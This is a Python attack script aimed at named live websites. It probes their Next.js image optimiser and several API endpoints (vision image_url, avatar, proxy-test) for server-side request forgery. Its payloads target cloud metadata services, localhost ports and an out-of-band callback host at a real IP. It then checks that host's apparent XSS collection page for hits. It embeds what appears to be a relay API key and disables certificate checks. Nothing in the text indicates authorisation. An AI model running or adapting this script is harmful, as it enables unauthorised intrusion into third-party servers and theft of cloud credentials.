import json, time, urllib.request, urllib.error, ssl, urllib.parse
ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
UA="Mozilla/5.0"
HUB="http://176.53.158.34/api/x/"

def req(method, url, headers=None, data=None, timeout=20):
    h={"User-Agent":UA}
    if headers: h.update(headers)
    r=urllib.request.Request(url, data=data, method=method, headers=h)
    try:
        with urllib.request.urlopen(r, timeout=timeout, context=ctx) as resp:
            b=resp.read(4000)
            return resp.status, dict(resp.headers), b
    except urllib.error.HTTPError as e:
        try: b=e.read(4000)
        except Exception: b=b""
        return e.code, dict(e.headers or {}), b
    except Exception as e:
        return "ERR", {}, str(e)[:200].encode()

def show(tag, s, h, b):
    ct=h.get("Content-Type") or h.get("content-type") or ""
    print(f"[{tag}] status={s} ct={ct} len={len(b)}")
    t=b[:400].decode("utf-8","replace").replace("\n"," ")
    print("   ", t[:400])

def nimg(host, urlparam, tag, w=64):
    u=f"https://{host}/_next/image?url={urllib.parse.quote(urlparam, safe='')}&w={w}&q=75"
    s,h,b=req("GET", u, {"Accept":"image/avif,image/webp,image/png,*/*"})
    show(tag, s, h, b)

print("===== richguyone.com /_next/image")
nimg("richguyone.com","https://richguyone.com/robots.txt","rg-base-robots")
nimg("richguyone.com",HUB+"246506-nimg-rg","rg-oob")
nimg("richguyone.com","http://169.254.169.254/latest/meta-data/","rg-imds")
nimg("richguyone.com","http://100.100.100.200/latest/meta-data/","rg-aliyun")
nimg("richguyone.com","http://127.0.0.1:3000/","rg-lh3000")
nimg("richguyone.com","http://127.0.0.1:80/","rg-lh80")

print("===== g.hotkey.top /_next/image")
nimg("g.hotkey.top","https://g.hotkey.top/favicon.ico","gh-base")
nimg("g.hotkey.top",HUB+"246506-nimg-gh","gh-oob")
nimg("g.hotkey.top","http://169.254.169.254/latest/meta-data/","gh-imds")
nimg("g.hotkey.top","http://100.100.100.200/latest/meta-data/","gh-aliyun")
nimg("g.hotkey.top","http://127.0.0.1:3000/","gh-lh3000")

print("===== 1keys.ai /_next/image probe")
nimg("1keys.ai","https://1keys.ai/robots.txt","1k-base")

print("===== richguyone relay-gw vision image_url SSRF")
RL="sk-rg-relay-90b1ddfa21e60a96de18f3990cc6"
for model in ["gemini-3.8-flash","gpt-6.3-astra","claude-opus-5-5"]:
    body={"model":model,"max_tokens":16,"messages":[{"role":"user","content":[
        {"type":"text","text":"hi"},
        {"type":"image_url","image_url":{"url":HUB+"246506-vision-"+model}}]}]}
    s,h,b=req("POST","https://richguyone.com/api/v1/relay-gw/v1/chat/completions",
              {"Authorization":"Bearer "+RL,"Content-Type":"application/json"}, json.dumps(body).encode(), 40)
    show("vision-"+model, s, h, b)

print("===== richguyone misc anon")
s,h,b=req("GET","https://richguyone.com/api/tickets/public/image?id=1&ticketNo=x&key=y")
show("tickets-pub-img", s, h, b)
s,h,b=req("GET","https://richguyone.com/api/avatar?u="+urllib.parse.quote(HUB+"246506-avatar")+"&v=x")
show("avatar", s, h, b)
s,h,b=req("POST","https://richguyone.com/api/kvtgemeni/google/proxy-test",
          {"Origin":"https://richguyone.com","Content-Type":"application/json"},
          json.dumps({"taskId":1,"protocol":"http","proxyUrl":"http://176.53.158.34:80"}).encode())
show("proxy-test-anon", s, h, b)

print("===== hub check")
s,h,b=req("GET","http://176.53.158.34/xss/admin", timeout=20)
print("hub", s, len(b))
txt=b.decode("utf-8","replace")
print("hits246506:", txt.count("246506"))
i=txt.find("246506")
if i>=0: print(txt[max(0,i-300):i+300])
